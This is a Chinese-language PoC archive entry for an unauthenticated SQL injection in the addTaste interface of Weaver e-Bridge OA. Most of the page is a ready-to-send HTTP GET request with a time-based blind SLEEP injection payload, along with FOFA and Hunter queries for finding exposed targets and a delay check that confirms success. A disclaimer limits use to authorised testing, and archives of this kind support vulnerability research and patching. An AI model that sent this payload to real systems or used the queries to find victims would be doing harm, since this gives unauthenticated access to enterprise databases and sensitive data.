---
title: 泛微云桥 e-Bridge addTaste接口SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微云桥
published: '2024-01-15'
poc: Public
language: http
source: https://github.com/wy876/POC/assets/139549762/0aee421c-131e-4a03-b2d9-c046abdb27f2)
biupoc_url: https://poc.biu.life/ti/zKs3c6aRkhnCFOalE6qqlc2lf2saDPqSmAIj-vTe25y_6QVN825Pd_67mqmmMdRDZfV78Xy7ENCXr3Iy_SzGh6lFYt38BrPAapR-ex1M
references:
- https://www.ddpoc.com/DVB-2024-5973.html
---

# 泛微云桥 e-Bridge addTaste接口SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zKs3c6aRkhnCFOalE6qqlc2lf2saDPqSmAIj-vTe25y_6QVN825Pd_67mqmmMdRDZfV78Xy7ENCXr3Iy_SzGh6lFYt38BrPAapR-ex1M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微云桥
- **收录日期**：2024-01-15
- **PoC 状态**：Public

## 描述

泛微云桥e-BridgeOA是一种基于云计算和移动互联网技术的企业办公自动化（OA）解决方案。它由中国的企业软件开发公司泛微软件开发，旨在帮助企业实现高效的办公管理和协同工作。由于泛微云桥e-Bridge平台addTaste接口存在SQL注入漏洞，未经身份认证的攻击者可以利用该漏洞获取数据库权限及数据库的敏感数据。

## PoC

```http
## 泛微云桥 e-Bridge addTaste接口SQL注入漏洞



e-Bridge 提供了一套全面的办公自动化工具，包括文档管理、流程管理、协同办公、知识管理、移动办公等功能。它的核心理念是将企业内部的各种业务流程数字化，并通过云端技术实现跨部门、跨地域的协同办公和信息共享。该系统 addTaste接口存在SQL注入漏洞，通过此漏洞攻击者可获取企业数据库敏感数据。





## fofa

```

app="泛微-云桥e-Bridge"

```

## hunter

```

app.name="泛微云桥 e-Bridge OA"

```



## poc

```

GET /taste/addTaste?company=1&userName=1&openid=1&source=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(9-(IF(18015%3e3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36

Accept: */*

Cookie: EBRIDGE_JSESSIONID=CAE1276AE2279FD98B96C54DE624CD18; sl-session=BmCjG8ZweGWzoSGpQ1QgQg==; EBRIDGE_JSESSIONID=21D2D790531AD7941D060B411FABDC10

Accept-Encoding: gzip

SL-CE-SUID: 25

```

延迟时间大于5秒



![0369e1c147602f35b76105a4f2aebd91](https://github.com/wy876/POC/assets/139549762/0aee421c-131e-4a03-b2d9-c046abdb27f2)
```

独立文件：[`pocs/2024/2024_泛微云桥-e-bridge-addtaste接口sql注入漏洞.http`](../../pocs/2024/2024_泛微云桥-e-bridge-addtaste接口sql注入漏洞.http)


## 参考链接

- 来源：https://github.com/wy876/POC/assets/139549762/0aee421c-131e-4a03-b2d9-c046abdb27f2)
- https://www.ddpoc.com/DVB-2024-5973.html
